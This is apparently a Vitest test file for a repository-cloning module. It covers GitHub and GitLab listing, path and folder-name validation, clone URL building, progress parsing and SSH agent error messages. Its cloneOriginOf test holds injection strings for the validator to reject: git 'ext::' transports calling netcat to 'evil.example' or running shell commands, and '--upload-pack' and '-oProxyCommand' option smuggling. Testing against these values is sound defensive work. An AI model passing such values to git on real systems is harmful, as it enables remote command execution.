import { describe, expect, it } from 'vitest';
import {
  agentKeyNames,
  refusedAgentKeysMessage,
  cloneOriginOf,
  hostCloneAuthMessage,
  originHost,
  cloneErrorMessage,
  cloneUrl,
  groupRepos,
  isFolderName,
  isRepoPath,
  mapGithubRepos,
  mapGitlabProjects,
  nextPageUrl,
  parseCloneProgress,
  type HostedRepo,
} from './model';

const repo = (owner: string, name: string, over: Partial<HostedRepo> = {}): HostedRepo => ({
  provider: 'github',
  repoPath: `${owner}/${name}`,
  folderName: name,
  displayName: name,
  owner,
  description: null,
  private: false,
  archived: false,
  webUrl: null,
  updatedAt: null,
  ...over,
});

describe('mapGithubRepos', () => {
  it('maps the user/repos rows and drops malformed ones', () => {
    const rows = mapGithubRepos([
      {
        name: 'production-pipeline',
        full_name: 'acme/production-pipeline',
        owner: { login: 'acme' },
        description: 'CI for acme',
        private: true,
        archived: false,
        html_url: 'https://github.com/acme/production-pipeline',
        pushed_at: '2026-10-01T10:00:00Z',
      },
      { name: 'broken' },
      null,
      // An option-shaped name never reaches a clone URL.
      { name: '-x', full_name: 'acme/-x', owner: { login: 'acme' } },
    ]);
    expect(rows).toEqual([
      {
        provider: 'github',
        repoPath: 'acme/production-pipeline',
        folderName: 'production-pipeline',
        displayName: 'production-pipeline',
        owner: 'acme',
        description: 'CI for acme',
        private: true,
        archived: false,
        webUrl: 'https://github.com/acme/production-pipeline',
        updatedAt: '2026-10-01T10:00:00Z',
      },
    ]);
  });

  it('answers nothing for a non-list body (an error object)', () => {
    expect(mapGithubRepos({ message: 'Bad credentials' })).toEqual([]);
  });
});

describe('mapGitlabProjects', () => {
  it('lists a project under its full namespace and clones into its path, not its name', () => {
    const [row] = mapGitlabProjects([
      {
        name: 'Production Pipeline',
        path: 'production-pipeline',
        path_with_namespace: 'acme/platform/production-pipeline',
        namespace: { full_path: 'acme/platform' },
        last_activity_at: '2026-10-02T09:00:00Z',
      },
    ]);
    expect(row).toMatchObject({
      provider: 'gitlab',
      repoPath: 'acme/platform/production-pipeline',
      folderName: 'production-pipeline',
      displayName: 'Production Pipeline',
      owner: 'acme/platform',
      // The simple view carries no visibility: unknown, never "public".
      private: null,
    });
  });
});

describe('groupRepos', () => {
  it('puts the account’s own repos first, then owners and repos by name', () => {
    const groups = groupRepos(
      [repo('zeta', 'b'), repo('acme', 'web'), repo('emmaw', 'notes'), repo('acme', 'api')],
      'EmmaW',
    );
    expect(groups.map((g) => [g.owner, g.personal, g.repos.map((r) => r.folderName)])).toEqual([
      ['emmaw', true, ['notes']],
      ['acme', false, ['api', 'web']],
      ['zeta', false, ['b']],
    ]);
  });

  it('keeps a repo listed on two pages once', () => {
    const groups = groupRepos([repo('acme', 'api'), repo('acme', 'api')], null);
    expect(groups[0].repos).toHaveLength(1);
  });
});

describe('nextPageUrl', () => {
  it('reads the next link out of a Link header', () => {
    expect(
      nextPageUrl(
        '<https://api.github.com/user/repos?page=3>; rel="next", <https://api.github.com/user/repos?page=9>; rel="last"',
      ),
    ).toBe('https://api.github.com/user/repos?page=3');
    expect(nextPageUrl('<https://api.github.com/user/repos?page=1>; rel="prev"')).toBeNull();
    expect(nextPageUrl(null)).toBeNull();
  });
});

describe('isRepoPath', () => {
  it('takes owner/repo on GitHub and nested groups on GitLab', () => {
    expect(isRepoPath('github', 'acme/production-pipeline')).toBe(true);
    expect(isRepoPath('github', 'acme/.github')).toBe(true);
    expect(isRepoPath('github', 'acme/platform/x')).toBe(false);
    expect(isRepoPath('gitlab', 'acme/platform/production-pipeline')).toBe(true);
    expect(isRepoPath('gitlab', 'acme')).toBe(false);
  });

  it('refuses anything that could escape the URL or read as an option', () => {
    for (const bad of [
      'acme/..',
      '@main/acme',
      'acme/-upload-pack=x',
      'acme/a b',
      'acme/a?x',
      '',
    ]) {
      expect(isRepoPath('gitlab', bad), bad).toBe(false);
    }
    expect(isRepoPath('github', 42)).toBe(false);
  });
});

describe('isFolderName', () => {
  it('takes a plain folder name', () => {
    expect(isFolderName('production-pipeline')).toBe(true);
    expect(isFolderName('.github')).toBe(true);
  });

  it('refuses separators, dot folders, options and names Windows rejects', () => {
    for (const bad of ['', '.', '..', 'a/b', 'a\\b', '-x', 'a:b', 'a?', 'name.', ' x', 'a\0b']) {
      expect(isFolderName(bad), JSON.stringify(bad)).toBe(false);
    }
  });
});

describe('cloneUrl', () => {
  it('builds both URL kinds from the provider host', () => {
    expect(cloneUrl('github.com', 'acme/web', 'https')).toBe('https://github.com/acme/web.git');
    expect(cloneUrl('gitlab.com', 'acme/platform/web', 'ssh')).toBe(
      'git@gitlab.com:acme/platform/web.git',
    );
  });
});

describe('cloneErrorMessage', () => {
  it('says what to do about the common failures', () => {
    expect(
      cloneErrorMessage(
        "fatal: could not read Username for 'https://github.com': terminal prompts disabled",
        'GitHub',
      ),
    ).toMatch(/GitHub refused the credentials/);
    expect(cloneErrorMessage('remote: Repository not found.\nfatal: …', 'GitHub')).toMatch(
      /Repository not found/,
    );
    expect(
      cloneErrorMessage(
        "fatal: unable to access 'https://gitlab.com/': Could not resolve host",
        'GitLab',
      ),
    ).toBe('Could not reach GitLab - check the connection and try again.');
  });

  it('falls back to git’s last line without its prefix', () => {
    expect(cloneErrorMessage('Cloning into x...\nfatal: something odd\n', 'GitHub')).toBe(
      'something odd',
    );
    expect(cloneErrorMessage('', 'GitHub')).toBe('The clone failed.');
  });
});

describe('parseCloneProgress', () => {
  it('reads the last redraw of a phase line', () => {
    // git redraws with \r; one chunk often carries several redraws.
    expect(
      parseCloneProgress(
        'Receiving objects:  10% (10/100)\rReceiving objects:  45% (45/100), 1.20 MiB | 2.00 MiB/s\r',
      ),
    ).toEqual({ phase: 'receiving', percent: 45, overall: 44 });
  });

  it('weights each phase into one bar that only moves forward', () => {
    const at = (line: string): number => parseCloneProgress(line)!.overall;
    const steps = [
      'remote: Enumerating objects: 100, done.',
      'remote: Counting objects:  50% (50/100)',
      'remote: Compressing objects: 100% (80/80), done.',
      'Receiving objects:   0% (0/100)',
      'Receiving objects: 100% (100/100), 3.1 MiB | 4 MiB/s, done.',
      'Resolving deltas:  50% (20/40)',
      'Updating files: 100% (12/12), done.',
    ]
      .filter((l) => parseCloneProgress(l))
      .map(at);
    expect(steps).toEqual([...steps].sort((a, b) => a - b));
    expect(steps.at(-1)).toBe(100);
  });

  it('answers null for lines that carry no percent', () => {
    expect(parseCloneProgress("Cloning into 'production-pipeline'...\n")).toBeNull();
    expect(parseCloneProgress('remote: Enumerating objects: 100, done.')).toBeNull();
    expect(
      parseCloneProgress('warning: redirecting to https://github.com/acme/web.git/'),
    ).toBeNull();
  });
});

describe('cloneOriginOf', () => {
  it('passes ssh://, https:// and scp-like origins', () => {
    for (const url of [
      'git@github.com:acme/production-pipeline.git',
      'github.com:acme/production-pipeline',
      'gh-work:acme/production-pipeline.git',
      'ssh://git@git.example.com:2222/acme/tools.git',
      'https://github.com/acme/production-pipeline',
      'https://[::1]:8443/acme/x.git',
    ]) {
      expect(cloneOriginOf(url), url).toBe(url);
    }
    expect(cloneOriginOf('  git@github.com:acme/x.git\n')).toBe('git@github.com:acme/x.git');
  });

  it('drops a password from ssh and anything before @ from https - a token stays here', () => {
    expect(cloneOriginOf('https://x-access-token:ghp_abc@github.com/acme/x.git')).toBe(
      'https://github.com/acme/x.git',
    );
    expect(cloneOriginOf('https://emmaw@git.example.com/acme/x.git')).toBe(
      'https://git.example.com/acme/x.git',
    );
    expect(cloneOriginOf('ssh://emmaw:pw@git.example.com/acme/x.git')).toBe(
      'ssh://emmaw@git.example.com/acme/x.git',
    );
  });

  it('refuses ext::, file://, other schemes, local paths and anything option-shaped', () => {
    for (const url of [
      'ext::nc%Sevil.example%S22',
      'ext::sh -c touch% /tmp/pwned',
      'EXT::x',
      'file:///srv/git/acme.git',
      'git://git.example.com/acme.git',
      'http://git.example.com/acme.git',
      '/srv/git/acme.git',
      './acme',
      '@main/acme.git',
      'C:\\repos\\acme',
      'C:/repos/acme',
      '-uhttps://evil.example/x',
      '--upload-pack=touch /tmp/pwned',
      'ssh://-oProxyCommand=touch/x',
      '-oProxyCommand=x:acme/x',
      'host:-oProxyCommand',
      'git@github.com:acme/x .git',
      '',
      42,
      null,
    ]) {
      expect(cloneOriginOf(url), String(url)).toBeNull();
    }
  });

  it('names the server of an origin and words a refusal on the host', () => {
    expect(originHost('git@github.com:acme/x.git')).toBe('github.com');
    expect(originHost('ssh://git@git.example.com:2222/acme/x.git')).toBe('git.example.com');
    expect(hostCloneAuthMessage('build-box')).toBe(
      "build-box's credentials were refused - turn on Forward SSH agent for build-box, or add a key there.",
    );
  });
});

describe('the keys a forwarded agent offered', () => {
  it('reads each key by its comment, else its type and fingerprint', () => {
    const list = [
      '256 SHA256:AbCdEfGhIjKlMnOpQrStUvWxYz0123456789abcdefg Hetzner (ED25519)',
      '3072 SHA256:ZyXwVuTsRqPoNmLkJiHgFeDcBa9876543210zyxwvut emmaw@example.com work (RSA)',
      '256 SHA256:QqQqQqQqQqQqQqQqQqQqQqQqQqQqQqQqQqQqQqQqQqQ no comment (ECDSA)',
      'The agent has no identities.',
      '',
    ].join('\n');
    expect(agentKeyNames(list)).toEqual([
      'Hetzner',
      'emmaw@example.com work',
      'ECDSA key SHA256:QqQqQqQq…',
    ]);
  });

  it('says which keys were refused and why a file key is not among them', () => {
    expect(refusedAgentKeysMessage('build-box', 'GitHub', ['Hetzner'])).toBe(
      'GitHub refused the key "Hetzner" that build-box got from this computer\'s ssh agent. Keys kept only in files (like ~/.ssh/id_rsa) are not forwarded - add the key that works for GitHub to your ssh agent, or add the offered key to your GitHub account.',
    );
    expect(refusedAgentKeysMessage('build-box', 'GitHub', ['a', 'b'])).toContain(
      'refused the keys "a", "b"',
    );
  });
});
